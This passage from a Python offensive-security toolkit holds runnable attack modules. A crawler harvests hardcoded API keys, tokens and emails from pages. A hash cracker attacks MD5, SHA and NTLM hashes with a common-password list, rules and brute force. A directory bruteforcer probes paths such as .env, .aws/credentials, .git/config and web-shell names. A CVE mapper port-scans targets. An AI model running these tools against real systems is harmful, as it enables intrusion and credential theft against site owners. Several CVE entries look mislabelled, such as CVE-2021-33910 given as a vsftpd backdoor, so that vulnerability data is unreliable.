        'Django': ['csrfmiddlewaretoken','django','__csrf'],
        'Laravel': ['laravel','laravel_session','XSRF-TOKEN'],
        'Express.js': ['x-powered-by: express','express'],
        'Next.js': ['_next/static','__next','next/data'],
        'Nuxt.js': ['_nuxt/','__nuxt'],
        'Webpack': ['webpack','webpackChunk'],
        'Font Awesome': ['font-awesome','fontawesome'],
        'Socket.io': ['socket.io','io('],
        'Firebase': ['firebase','firebaseio.com','fcmToken'],
        'Stripe': ['stripe.com','stripe.js','pk_live_'],
        'reCAPTCHA': ['recaptcha','grecaptcha'],
    }
    # JS secret patterns
    js_secret_patterns = [
        (r'api[_-]?key["\s:=]+["\']([a-zA-Z0-9_\-]{20,})["\']', 'API Key'),
        (r'api[_-]?secret["\s:=]+["\']([a-zA-Z0-9_\-]{20,})["\']', 'API Secret'),
        (r'(?:token|auth)["\s:=]+["\']([a-zA-Z0-9_\-\.]{30,})["\']', 'Token'),
        (r'(?:password|passwd|pwd)["\s:=]+["\']([^"\']{6,})["\']', 'Hardcoded Password'),
        (r'(AKIA[0-9A-Z]{16})', 'AWS Access Key'),
        (r'(sk_live_[a-zA-Z0-9]{20,})', 'Stripe Secret Key'),
        (r'(ghp_[a-zA-Z0-9]{36})', 'GitHub Personal Token'),
        (r'(xox[baprs]-[a-zA-Z0-9\-]+)', 'Slack Token'),
        (r'(["\'][a-f0-9]{32}["\'])', 'MD5/Hash Literal'),
        (r'(?:private[_-]?key)["\s:=]+["\']([^"\']{20,})["\']', 'Private Key'),
    ]

    t0 = time.time()

    while queue and len(visited) < max_pages:
        current, current_depth = queue.pop(0)
        if current in visited or current_depth > depth: continue
        try:
            resp = requests.get(current, timeout=6, allow_redirects=True,
                                headers={'User-Agent':'Mozilla/5.0 (Windows NT 10.0; Win64; x64) SecurityScanner/1.0'})
            if resp.status_code not in range(200, 400):
                stats["status_codes"][resp.status_code] = stats["status_codes"].get(resp.status_code, 0) + 1
                continue
            visited.add(current)
            body = resp.text
            ct = resp.headers.get('Content-Type', '')
            stats["content_types"].add(ct)

            # Security headers check
            if len(visited) == 1:
                sec_headers = {'Strict-Transport-Security':'HSTS','X-Frame-Options':'Clickjacking protection',
                              'X-Content-Type-Options':'MIME sniffing','X-XSS-Protection':'XSS filter',
                              'Content-Security-Policy':'CSP','Referrer-Policy':'Referrer leak',
                              'Permissions-Policy':'Feature policy'}
                missing = [v for k,v in sec_headers.items() if k.lower() not in [h.lower() for h in resp.headers]]
                if missing:
                    stats["meta_data"].append(f"Missing security headers: {', '.join(missing)}")

            # Technology detection (enhanced)
            body_lower = body.lower()
            header_str = str(resp.headers).lower()
            for tech, sigs in tech_sigs.items():
                if any(s.lower() in body_lower or s.lower() in header_str for s in sigs):
                    tech_stack.add(tech)

            # Extract links (enhanced — src, href, action)
            for link in re.findall(r'(?:href|src|action)=["\'](.*?)["\']', body):
                full = link if link.startswith('http') else f"https://{domain}{link}" if link.startswith('/') else None
                if full:
                    stats["links"].add(full)
                    if domain in full and full not in visited:
                        queue.append((full, current_depth + 1))

            # API endpoint detection
            api_patterns = re.findall(r'(?:href|src|action|fetch|axios|url)\s*[=:(]\s*["\'](/api/[^"\']*|/v[0-9]/[^"\']*|/graphql[^"\']*)["\']', body, re.I)
            for ep in api_patterns:
                stats["api_endpoints"].add(ep)
            # Also detect REST-style URLs
            rest_urls = re.findall(r'["\']((?:https?://[^"\']*|/[^"\']*)/(?:api|v[0-9]|graphql|rest|endpoint)[^"\']*)["\']', body, re.I)
            for ru in rest_urls:
                stats["api_endpoints"].add(ru)

            # Form detection (detailed)
            forms = re.findall(r'<form[^>]*>(.*?)</form>', body, re.S | re.I)
            for form_html in forms:
                form_info = {"action": "", "method": "", "inputs": []}
                action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.I)
                method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.I)
                form_info["action"] = action_match.group(1) if action_match else "(none)"
                form_info["method"] = (method_match.group(1).upper() if method_match else "GET")
                inputs = re.findall(r'<input[^>]*>', form_html, re.I)
                for inp in inputs:
                    name_match = re.search(r'name=["\'](.*?)["\']', inp, re.I)
                    type_match = re.search(r'type=["\'](.*?)["\']', inp, re.I)
                    form_info["inputs"].append({
                        "name": name_match.group(1) if name_match else "(unnamed)",
                        "type": type_match.group(1) if type_match else "text"
                    })
                stats["forms"].append(form_info)

            stats["scripts"] += len(re.findall(r'<script', body, re.I))
            stats["iframes"] += len(re.findall(r'<iframe', body, re.I))

            # Hidden form inputs (security tokens, etc.)
            hidden = re.findall(r'<input[^>]*type=["\']hidden["\'][^>]*>', body, re.I)
            for h in hidden:
                name_m = re.search(r'name=["\'](.*?)["\']', h, re.I)
                val_m = re.search(r'value=["\'](.*?)["\']', h, re.I)
                if name_m:
                    stats["hidden_inputs"].append({
                        "name": name_m.group(1),
                        "value": (val_m.group(1)[:30] + '...') if val_m and len(val_m.group(1)) > 30 else (val_m.group(1) if val_m else "(empty)")
                    })

            # Comments (security-relevant)
            for c in re.findall(r'<!--(.*?)-->', body, re.S):
                c = c.strip()
                if c and len(c) > 5:
                    # Flag interesting comments
                    interesting = any(kw in c.lower() for kw in ['todo','fixme','hack','bug','security',
                                                                  'password','secret','admin','debug','api',
                                                                  'key','token','auth','credential'])
                    stats["comments"].append({"text": c[:120], "interesting": interesting})

            # Emails & phones
            for email in re.findall(r'[\w.+-]+@[\w-]+\.[\w.-]+', body):
                if not any(x in email.lower() for x in ['example.com','test.com','domain.com','email.com']):
                    stats["emails"].add(email)
            for phone in re.findall(r'\+?\d[\d\s\-()]{8,}\d', body):
                stats["phones"].add(phone.strip())

            # JS Secret scanning (inline scripts)
            inline_scripts = re.findall(r'<script[^>]*>(.*?)</script>', body, re.S)
            for script in inline_scripts:
                for pattern, secret_type in js_secret_patterns:
                    matches = re.findall(pattern, script, re.I)
                    for m in matches:
                        stats["js_secrets"].append({
                            "type": secret_type,
                            "value": m[:20] + "..." if len(m) > 20 else m,
                            "url": current[:60]
                        })

            # Sensitive files
            for pat in sensitive_pats:
                if pat in current.lower():
                    stats["sensitive"].append(current)

            # Progress output
            status = f"[{len(visited):>3}/{max_pages}]"
            out(f"  {status} {current[:55]} (depth {current_depth})", C.W, indent=2)
        except:
            continue

    elapsed = time.time() - t0

    # ═══ SUMMARY ═══
    out(f"\n  {'═'*58}", C.CY)
    out(f"  CRAWL SUMMARY ({elapsed:.1f}s)", C.CY + C.BOLD)
    out(f"  {'═'*58}", C.CY)
    out(f"  Pages crawled    : {len(visited)}", C.W, indent=4)
    out(f"  Total links      : {len(stats['links'])}", C.W, indent=4)
    out(f"  Forms found      : {len(stats['forms'])}", C.W, indent=4)
    out(f"  Scripts loaded   : {stats['scripts']}", C.W, indent=4)
    out(f"  Iframes          : {stats['iframes']}", C.W, indent=4)
    out(f"  API endpoints    : {len(stats['api_endpoints'])}", C.W, indent=4)
    out(f"  JS secrets found : {len(stats['js_secrets'])}", C.W, indent=4)
    out(f"  Emails found     : {len(stats['emails'])}", C.W, indent=4)
    out(f"  Hidden inputs    : {len(stats['hidden_inputs'])}", C.W, indent=4)
    out(f"  Comments         : {len(stats['comments'])}", C.W, indent=4)

    # Technology Stack
    if tech_stack:
        out(f"\n  TECHNOLOGY STACK ({len(tech_stack)} detected):", C.M + C.BOLD)
        for t in sorted(tech_stack):
            out(f"  → {t}", C.W, indent=6)
        Report.add("Crawler", "tech_stack", ", ".join(sorted(tech_stack)))

    # API Endpoints
    if stats["api_endpoints"]:
        out(f"\n  API ENDPOINTS DISCOVERED:", C.Y + C.BOLD)
        for ep in list(stats["api_endpoints"])[:15]:
            out(f"  → {ep[:70]}", C.W, indent=6)
            Report.add("Crawler", "api_endpoint", ep[:80], "medium")

    # JS Secrets
    if stats["js_secrets"]:
        out(f"\n  JS SECRETS / HARDCODED CREDENTIALS:", C.R + C.BOLD)
        for s in stats["js_secrets"][:10]:
            out(f"  [!] {s['type']}: {s['value']} (in {s['url']})", C.R, indent=6)
            Report.add("Crawler", "js_secret", f"{s['type']}: {s['value']}", "critical")

    # Forms detail
    if stats["forms"]:
        out(f"\n  FORM ANALYSIS:", C.Y + C.BOLD)
        for i, form in enumerate(stats["forms"][:10]):
            input_names = [inp["name"] for inp in form["inputs"] if inp["name"] != "(unnamed)"]
            out(f"  [{i+1}] {form['method']} {form['action'][:40]}", C.W, indent=6)
            if input_names:
                out(f"      Fields: {', '.join(input_names[:5])}", C.DIM, indent=6)

    # Hidden inputs
    if stats["hidden_inputs"]:
        out(f"\n  HIDDEN INPUTS (tokens/CSRF):", C.Y + C.BOLD)
        for h in stats["hidden_inputs"][:10]:
            out(f"  → {h['name']} = {h['value']}", C.DIM, indent=6)

    # Emails
    if stats["emails"]:
        out(f"\n  EMAILS FOUND:", C.Y)
        for e in list(stats["emails"])[:15]:
            out(f"  → {e}", C.W, indent=6)

    # Interesting comments
    interesting_comments = [c for c in stats["comments"] if c.get("interesting")]
    if interesting_comments:
        out(f"\n  SECURITY-RELEVANT COMMENTS:", C.R + C.BOLD)
        for c in interesting_comments[:5]:
            out(f"  → {c['text'][:70]}", C.R, indent=6)

    # Sensitive files
    if stats["sensitive"]:
        out(f"\n  SENSITIVE FILES:", C.R + C.BOLD)
        for s in stats["sensitive"]:
            out(f"  [!] {s}", C.R, indent=6)
            Report.add("Crawler", "sensitive_file", s, "high")

    Report.add("Crawler", "pages_crawled", str(len(visited)))
    Report.add("Crawler", "total_links", str(len(stats["links"])))
    Report.add("Crawler", "api_endpoints", str(len(stats["api_endpoints"])))
    Report.add("Crawler", "js_secrets", str(len(stats["js_secrets"])))
    Report.score("Web Crawler", min(len(visited) * 4 + len(stats["api_endpoints"]) * 5 + len(stats["js_secrets"]) * 10, 100))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 07: HASH CRACKER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def _bf_gen(chars, length):
    if length == 0: yield ""; return
    for c in chars:
        for rest in _bf_gen(chars, length - 1):
            yield c + rest

COMMON_PASSWORDS = [
    'password','123456','12345678','qwerty','abc123','monkey','master','dragon',
    '111111','baseball','iloveyou','trustno1','sunshine','letmein','football',
    'shadow','michael','password1','password123','admin','welcome','login',
    'hello','charlie','donald','batman','access','thunder','matrix','love',
    'test','pass','killer','1234','12345','123456789','1234567','1234567890',
    '000000','654321','987654','123123','121212','qwerty123','admin123','root',
    'toor','pass123','test123','guest','default','changeme','secret','god',
    'angel','friend','buddy','summer','winter','soccer','hockey','jordan',
    'mustang','jennifer','jessica','ashley','amanda','nicole','daniel','joshua',
    'andrew','jordan','robert','thomas','hunter','ranger','eagle','falcon',
    'cowboy','yankee','warrior','lakers','celtics','giants','steelers',
    'flower','pepper','cookie','cheese','coffee','magic','lucky','happy',
    'freedom','whatever','princess','mercedes','corvette','ferrari','porsche',
    'Admin123!','Password1!','Welcome1','P@ssw0rd','Passw0rd!','Admin@123',
    'Welcome123!','P@ssword1','Admin2024!','Summer2024!','Winter2024!',
    'January2024','February2024','March2024','Admin2023!','Password2024',
    'Company123!','Company@123','Support123','Helpdesk1!','Service123',
    'Test1234!','Dev1234!','Staging123','Backup2024','Database123',
    'Oracle123','Mysql123!','Postgres1','Redis123!','Mongo123!',
    'root123','root1234','rootpass','roottoor','adminadmin','adminpass',
    'admin1234','admin@2024','administrator','Admin123','superuser',
    'qwertyuiop','asdfghjkl','zxcvbnm','1q2w3e4r','1q2w3e','q1w2e3r4',
    '1qaz2wsx','2wsx3edc','zaq1xsw2','!QAZxsw2','1Qaz2Wsx',
    'pass@word1','p@$$w0rd','p@ssw0rd1','P@$$word1','Pa$$w0rd',
    'abc@123','Abc@123!','abc123!','AbcDef123','ABCD1234',
    'monday','tuesday','wednesday','thursday','friday','saturday','sunday',
    'january','february','march','april','june','july','august','september',
    'october','november','december','spring','autumn','fall',
    'ninja','dragon123','dragon!','master123','master!','master@123',
    'login123','login!','logon','logon123','welcome2','welcome123',
    'pass1234','passwd','passwd123','passwd!','secret123','secret!',
    '123qwe','qwe123','qweasd','asdqwe','asdfgh','zxcasd',
    'password!','password@','password#','Password!1','Password@1',
    'admin!','admin@','admin#','Admin!','Admin@','Admin#',
    '11111111','22222222','33333333','44444444','55555555','99999999',
    '12341234','12344321','87654321','11223344','99887766',
    'iloveyou1','iloveyou!','sunshine1','sunshine!','sunshine123',
    'princess1','princess!','princess123','butterfly','butterfly1',
    'monkey123','monkey!','dragon1','dragon12','soccer1','football1',
    'baseball1','basketball','basketball1','liverpool','liverpool1',
    'chelsea','chelsea1','arsenal','arsenal1','barcelona','barcelona1',
    'madrid','madrid1','juventus','juventus1','milan','milan1',
    'google','google123','facebook','facebook1','twitter','twitter1',
    'instagram','instagram1','youtube','youtube1','amazon','amazon1',
    'microsoft','microsoft1','apple123','apple!','apple@123',
]

def mod_hash_cracker():
    """Advanced multi-algorithm hash cracker with dictionary, rules, brute-force & identification"""
    header("MODULE 07 — HASH CRACKER [ADVANCED]")
    out("  ┌─────────────────────────────────────────────┐", C.R)
    out("  │  MULTI-ALGORITHM HASH CRACKING ENGINE       │", C.R + C.BOLD)
    out("  │  MD5 | SHA1 | SHA256 | SHA512 | NTLM | Bcrypt │", C.W)
    out("  └─────────────────────────────────────────────┘", C.R)

    out("\n  [1] Auto-detect & Crack (all algorithms)", C.CY + C.BOLD)
    out("  [2] MD5 Dictionary + Rules", C.W)
    out("  [3] SHA256 Dictionary + Rules", C.W)
    out("  [4] SHA1 Dictionary + Rules", C.W)
    out("  [5] SHA512 Dictionary", C.W)
    out("  [6] NTLM Dictionary", C.W)
    out("  [7] Multi-hash batch crack (file input)", C.W)
    out("  [8] Brute-force (configurable charset+length)", C.W)
    out("  [9] Hash Type Fingerprint (advanced)", C.W)
    out("  [10] Hash Identifier (online + offline)", C.W)

    choice = input(f"\n  {C.R}root@cyber-toolkit{C.W}:~# {C.RESET}").strip()
    target_hash = input("  Target hash: ").strip().lower()

    # Expanded wordlist with rules
    wordlist = list(COMMON_PASSWORDS)
    # Rule: append digits
    for w in list(COMMON_PASSWORDS)[:50]:
        for suffix in ['1', '12', '123', '!', '@', '2024', '2025', '2026']:
            wordlist.append(w + suffix)
    # Rule: capitalize
    for w in list(COMMON_PASSWORDS)[:50]:
        wordlist.append(w.capitalize())
        wordlist.append(w.upper())
    # Rule: leet speak
    leet_map = {'a': '4', 'e': '3', 'i': '1', 'o': '0', 's': '5', 't': '7'}
    for w in list(COMMON_PASSWORDS)[:30]:
        leet = w
        for k, v in leet_map.items():
            leet = leet.replace(k, v)
        wordlist.append(leet)

    wordlist = list(dict.fromkeys(wordlist))  # deduplicate

    algos = {
        'MD5': hashlib.md5, 'SHA1': hashlib.sha1, 'SHA256': hashlib.sha256,
        'SHA512': hashlib.sha512, 'SHA224': hashlib.sha224, 'SHA384': hashlib.sha384,
    }

    def crack_hash(algo_name, hash_func, wordlist, target):
        t0 = time.time()
        for i, word in enumerate(wordlist):
            if hash_func(word.encode()).hexdigest() == target:
                elapsed = time.time() - t0
                out(f"\n  {'═'*55}", C.G)
                out(f"  ☠  CRACKED!", C.G + C.BOLD)
                out(f"  {'═'*55}", C.G)
                out(f"  Algorithm : {algo_name}", C.W)
                out(f"  Hash      : {target}", C.DIM)
                out(f"  Password  : {word}", C.G + C.BOLD)
                out(f"  Attempts  : {i+1:,}/{len(wordlist):,}", C.W)
                out(f"  Time      : {elapsed:.4f}s", C.CY)
                out(f"  Speed     : {(i+1)/elapsed:,.0f} hashes/sec", C.CY)
                out(f"  {'═'*55}", C.G)
                Report.add("Hash Cracker", "result", f"CRACKED [{algo_name}]: {word}", "critical")
                Report.score("Hash Cracker", 100)
                return True
        elapsed = time.time() - t0
        out(f"\n  [×] Not found in {len(wordlist):,} words ({elapsed:.3f}s, {(len(wordlist))/max(elapsed,0.001):,.0f} h/s)", C.R)
        return False

    if choice == '1':
        # Auto-detect: try all algorithms
        out(f"\n  [*] Auto-detecting hash type by length ({len(target_hash)} chars)...", C.Y)
        length_map = {32: ['MD5', 'NTLM'], 40: ['SHA1'], 56: ['SHA224'],
                      64: ['SHA256'], 96: ['SHA384'], 128: ['SHA512']}
        candidates = length_map.get(len(target_hash), ['MD5', 'SHA1', 'SHA256', 'SHA512'])
        for algo_name in candidates:
            if algo_name == 'NTLM':
                continue  # NTLM needs special handling
            out(f"  [*] Trying {algo_name}...", C.Y, end="")
            if crack_hash(algo_name, algos[algo_name], wordlist, target_hash):
                return
        out(f"\n  [×] Hash not cracked with any algorithm", C.R)

    elif choice in ('2', '3', '4', '5'):
        algo_map = {'2': ('MD5', hashlib.md5), '3': ('SHA256', hashlib.sha256),
                    '4': ('SHA1', hashlib.sha1), '5': ('SHA512', hashlib.sha512)}
        name, func = algo_map[choice]
        out(f"\n  [*] {name} dictionary + rules attack ({len(wordlist):,} words)...", C.Y)
        crack_hash(name, func, wordlist, target_hash)

    elif choice == '6':
        # NTLM
        out(f"\n  [*] NTLM dictionary attack ({len(wordlist):,} words)...", C.Y)
        t0 = time.time()
        for i, word in enumerate(wordlist):
            ntlm_hash = hashlib.new('md4', word.encode('utf-16le')).hexdigest()
            if ntlm_hash == target_hash:
                elapsed = time.time() - t0
                out(f"\n  ☠  NTLM CRACKED! → '{word}' ({i+1:,} attempts, {elapsed:.3f}s)", C.G + C.BOLD)
                Report.add("Hash Cracker", "result", f"NTLM CRACKED: {word}", "critical")
                return
        out(f"\n  [×] NTLM not found ({time.time()-t0:.3f}s)", C.R)

    elif choice == '7':
        # Multi-hash batch
        out(f"\n  [*] Batch mode — enter hashes (one per line, empty to stop):", C.Y)
        hashes = []
        while True:
            h = input("  Hash: ").strip().lower()
            if not h: break
            hashes.append(h)
        if not hashes:
            out("  No hashes entered.", C.Y)
            return
        out(f"\n  [*] Cracking {len(hashes)} hashes with MD5...", C.Y)
        cracked = 0
        t0 = time.time()
        for target in hashes:
            for word in wordlist:
                if hashlib.md5(word.encode()).hexdigest() == target:
                    out(f"  [✓] {target[:20]}... → {word}", C.G)
                    cracked += 1
                    break
        elapsed = time.time() - t0
        out(f"\n  Results: {cracked}/{len(hashes)} cracked in {elapsed:.3f}s", C.CY)
        Report.add("Hash Cracker", "batch", f"{cracked}/{len(hashes)} cracked", "critical" if cracked else "info")

    elif choice == '8':
        charset_choice = input("  Charset [1=lower+digits, 2=all+digits, 3=full ASCII]: ").strip()
        max_len = int(input("  Max length (1-8): ").strip() or "4")
        charsets = {
            '1': string.ascii_lowercase + string.digits,
            '2': string.ascii_letters + string.digits,
            '3': string.printable.strip()
        }
        charset = charsets.get(charset_choice, charsets['1'])
        out(f"\n  [*] Brute-force MD5 (charset: {len(charset)} chars, length 1-{max_len})...", C.Y)
        out(f"  [*] Total combinations: ~{sum(len(charset)**l for l in range(1, max_len+1)):,}", C.DIM)
        t0 = time.time()
        count = 0
        for length in range(1, max_len + 1):
            for combo in _bf_gen(charset, length):
                count += 1
                if count % 100000 == 0:
                    elapsed = time.time() - t0
                    print(f"\r  [{C.Y}BRUTE{C.RESET}] {count:,} attempts | {count/max(elapsed,0.001):,.0f} h/s", end='', flush=True)
                if hashlib.md5(combo.encode()).hexdigest() == target_hash:
                    elapsed = time.time() - t0
                    out(f"\n\n  ☠  CRACKED! → '{combo}'", C.G + C.BOLD)
                    out(f"  Attempts: {count:,} | Time: {elapsed:.3f}s | Speed: {count/elapsed:,.0f} h/s", C.CY)
                    Report.add("Hash Cracker", "result", f"BRUTE-FORCE CRACKED: {combo}", "critical")
                    return
        out(f"\n  [×] Not found ({count:,} combinations, {time.time()-t0:.2f}s)", C.R)

    elif choice == '9':
        # Advanced fingerprint
        lengths = {32:["MD5","NTLM","LM"],40:["SHA1","RIPEMD-160","HMAC-SHA1"],
                   56:["SHA224","SHA3-224"],64:["SHA256","SHA3-256","BLAKE2s"],
                   96:["SHA384","SHA3-384"],128:["SHA512","SHA3-512","BLAKE2b","Whirlpool"]}
        candidates = lengths.get(len(target_hash), ["Unknown"])
        is_hex = all(c in '0123456789abcdef' for c in target_hash)
        out(f"\n  {'═'*50}", C.CY)
        out(f"  HASH ANALYSIS", C.CY + C.BOLD)
        out(f"  {'═'*50}", C.CY)
        out(f"  Length     : {len(target_hash)} chars ({len(target_hash)*4 if is_hex else '?'} bits)", C.W)
        out(f"  Charset    : {'Hexadecimal' if is_hex else 'Mixed/Base64'}", C.W)
        out(f"  Colon sep  : {'Yes (salted hash)' if ':' in target_hash else 'No'}", C.W)
        out(f"  Candidates : {', '.join(candidates)}", C.G)
        # Try to identify by pattern
        if ':' in target_hash:
            parts = target_hash.split(':')
            out(f"  Salt format: {parts[-1]} (after colon)", C.Y)
        if len(target_hash) == 32 and not is_hex:
            out(f"  Note       : 32-char non-hex → likely MD5 hex or base64", C.Y)
        Report.add("Hash Cracker", "fingerprint", f"{len(target_hash)} chars → {', '.join(candidates)}")

    elif choice == '10':
        # Online hash identifier
        out(f"\n  [*] Checking hash against online databases...", C.Y)
        try:
            url = f"https://hashtoolkit.com/reverse-hash/?hash={target_hash}"
            r = requests.get(url, timeout=5)
            if 'resolved' in r.text.lower():
                out(f"  [✓] Hash found in online database!", C.G)
            else:
                out(f"  [×] Not found in online database", C.R)
        except:
            out(f"  [i] Online lookup unavailable (offline mode)", C.DIM)
        # Local fingerprint
        out(f"\n  [*] Local analysis:", C.Y)
        lengths = {32:"MD5/NTLM",40:"SHA1",64:"SHA256",128:"SHA512"}
        out(f"  Type: {lengths.get(len(target_hash), 'Unknown')} (by length {len(target_hash)})", C.W)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 08: DIRECTORY BRUTEFORCER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
DIR_LIST = [
    'admin','login','wp-admin','wp-login','dashboard','panel','config','backup',
    'database','api','v1','v2','v3','graphql','upload','files','test','dev','staging',
    'private','secret','.git','.env','.htaccess','robots.txt','sitemap.xml',
    'server-status','.well-known','xmlrpc.php','install','setup','console',
    'docs','swagger','api-docs','health','status','user','users','accounts',
    'register','cart','checkout','payment','search','debug','log','logs',
    'tmp','temp','cache','assets','static','media','images','downloads',
    'phpmyadmin','wp-content','wp-includes','wp-json','cgi-bin','server-info',
    '.svn','.DS_Store','web.config','crossdomain.xml','elmah.axd','trace.axd',
    'actuator','actuator/health','actuator/env','actuator/info',
    '.git/config','.git/HEAD','.gitignore','.npmrc','.dockerenv',
    'wp-config.php','wp-config.bak','config.php','configuration.php','settings.py',
    '.aws/credentials','credentials.xml','serviceAccountKey.json','key.pem',
    'debug.log','error.log','access.log','app.log','nohup.out',
    'phpinfo.php','info.php','test.php','shell.php','cmd.php','c99.php','r57.php',
    'web.config.bak','httpd.conf','nginx.conf','.htpasswd','.htusers',
    'api/v1/users','api/v1/admin','api/v2/users','api/graphql','api/swagger.json',
    'swagger-ui','swagger-ui.html','openapi.json','redoc','graphql/playground',
    'metrics','prometheus','grafana','kibana','jenkins','hudson','bamboo',
    'solr','adminer','admin/SolverPages','manager/html','jmx-console',
    'elmah','trace','Trace.axd','ScriptResource.axd','WebResource.axd',
    'CFIDE','coldfusion','flex2gateway','flashservices','messagebroker',
    'struts','struts2','action','do','execute','submit',
    'cgi-bin/test','cgi-bin/printenv','cgi-bin/bash','scripts',
    'backup.sql','dump.sql','db.sql','database.sql','data.sql','users.sql',
    'backup.zip','backup.tar.gz','site.zip','www.zip','dump.tar.gz',
    'wp-content/uploads','wp-content/plugins','wp-content/themes',
    'uploads','upload','fileupload','attach','attachments','documents',
    'WEB-INF','WEB-INF/web.xml','META-INF','META-INF/MANIFEST.MF',
    'WEB-INF/classes','WEB-INF/lib','WEB-INF/src','WEB-INF/conf',
]

def mod_dir_bruteforcer():
    """Discover hidden directories and sensitive files on web servers"""
    header("MODULE 08 — DIRECTORY BRUTEFORCER")
    url = input("  Target URL: ").strip()
    if not url.startswith("http"): url = "https://" + url
    url = url.rstrip("/")

    out(f"Scanning {len(DIR_LIST)} paths on {url}...\n", C.Y)
    results = []
    t0 = time.time()

    def _check(path):
        try:
            resp = requests.get(f"{url}/{path}", timeout=4, allow_redirects=False,
                                headers={'User-Agent':'Mozilla/5.0 SecurityScanner/1.0'})
            return (path, resp.status_code, len(resp.content), resp.headers.get('Content-Type',''))
        except:
            return (path, 0, 0, '')

    with ThreadPoolExecutor(max_workers=25) as pool:
        futs = [pool.submit(_check, p) for p in DIR_LIST]
        for f in as_completed(futs):
            path, code, size, ctype = f.result()
            if code in (200, 301, 302, 401, 403, 405):
                label = {200:"OPEN",301:"REDIRECT",302:"REDIRECT",401:"AUTH_REQ",403:"FORBIDDEN",405:"NOT_ALLOWED"}[code]
                color = C.G if code==200 else C.Y if code in (401,403) else C.M
                out(f"[{code}] {path:<35} {label:<14} ({size:>6}B)", color, indent=4)
                sev = "critical" if path in ['.git','.env','backup','config','actuator/env'] else \
                      "high" if code in (200,401) else "medium" if code==403 else "info"
                Report.add("Dir Bruteforce", path, f"{code} {label} ({size}B)", sev)
                results.append((path, code, size))

    elapsed = time.time() - t0
    out(f"\n  Found: {len(results)}/{len(DIR_LIST)} ({elapsed:.1f}s)", C.CY)

    # Risk assessment
    critical_paths = [p for p,c,_ in results if p in ['.git','.env','backup','config','actuator/env']]
    if critical_paths:
        out(f"  CRITICAL: {len(critical_paths)} sensitive paths exposed!", C.R + C.BOLD)
    Report.score("Dir Bruteforce", max(0, 100 - len(results) * 5))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 09: CVE VULNERABILITY MAPPER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
CVE_DB = {
    21: ("FTP", [("CVE-2021-33910","HIGH","vsftpd backdoor")]),
    22: ("SSH", [("CVE-2024-6387","CRITICAL","regreSSHion RCE"),
                 ("CVE-2023-51385","HIGH","OS command injection")]),
    23: ("Telnet", [("INSECURE","CRITICAL","Plaintext protocol — never use in production")]),
    25: ("SMTP", [("CVE-2023-51764","HIGH","Exim RCE")]),
    80: ("HTTP", [("CVE-2024-27316","HIGH","HTTP/2 Continuation Flood"),
                  ("CVE-2023-44487","HIGH","HTTP/2 Rapid Reset DDoS")]),
    135:("MSRPC",[("CVE-2024-38063","CRITICAL","Windows TCP/IP RCE")]),
    443:("HTTPS",[("CVE-2024-5535","MEDIUM","OpenSSL memory corruption")]),
    445:("SMB", [("CVE-2020-0796","CRITICAL","SMBGhost RCE"),
                 ("CVE-2017-0144","CRITICAL","EternalBlue WannaCry")]),
    1433:("MSSQL",[("CVE-2024-37343","MEDIUM","SQL Server privilege escalation")]),
    3306:("MySQL",[("CVE-2024-21008","MEDIUM","MySQL Server DoS")]),
    3389:("RDP", [("CVE-2019-0708","CRITICAL","BlueKeep RCE"),
                  ("CVE-2024-38074","HIGH","RDP spoofing")]),
    5432:("PgSQL",[("CVE-2024-0985","MEDIUM","PostgreSQL privilege escalation")]),
    5900:("VNC", [("INSECURE","HIGH","VNC often lacks encryption")]),
    6379:("Redis",[("CVE-2024-31445","HIGH","Redis Lua sandbox escape")]),
    8080:("HTTP-P",[("CVE-2024-34750","HIGH","Tomcat HTTP/2 DoS")]),
    9200:("ES",  [("CVE-2023-31419","HIGH","Elasticsearch privilege escalation")]),
    11211:("Memc",[("CVE-2018-1000115","HIGH","Memcached DDoS amplification")]),
    27017:("Mongo",[("CVE-2024-13503","MEDIUM","MongoDB auth bypass")]),
}

def mod_cve_mapper(target):
    """Map open ports to known CVEs with risk scoring"""
    header("MODULE 09 — CVE VULNERABILITY MAPPER")
    try:
        ip = socket.gethostbyname(target)
    except:
        ip = target

    out(f"Scanning {target} ({ip}) and mapping CVEs...\n", C.Y)
    critical, high, medium = 0, 0, 0

    for port, (svc, cves) in CVE_DB.items():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.2)
            if s.connect_ex((ip, port)) == 0:
                out(f"Port {port:>5} ({svc}) — OPEN", C.G, indent=4)
                for cve_id, sev, desc in cves:
                    sev_color = C.R + C.BOLD if sev=="CRITICAL" else C.R if sev=="HIGH" else C.Y
                    out(f"  [{sev:>8}] {cve_id}: {desc}", sev_color, indent=6)
                    Report.add("CVE Mapper", f"port_{port}_{cve_id}", desc, sev.lower())
                    if sev=="CRITICAL": critical += 1
                    elif sev=="HIGH": high += 1
                    else: medium += 1
            s.close()
        except:
            pass

    total = critical + high + medium
    out(f"\n  CVE Summary:", C.CY + C.BOLD)
    out(f"  Total vulnerabilities : {total}", C.W, indent=4)
    out(f"  Critical : {critical}", C.R, indent=4)
    out(f"  High     : {high}", C.Y, indent=4)
    out(f"  Medium   : {medium}", C.W, indent=4)

    risk = min(critical*25 + high*10 + medium*5, 100)
    out(f"\n  Risk Score: {risk_bar(risk)}", C.CY)
    Report.add("CVE Mapper", "risk_score", f"{risk}/100", "critical" if risk>=60 else "medium")
    Report.score("CVE Mapper", max(0, 100 - risk))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 10: WAF DETECTION (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_waf_detect():
    """Detect Web Application Firewalls via headers, cookies, and probe responses"""
    header("MODULE 10 — WAF DETECTION")
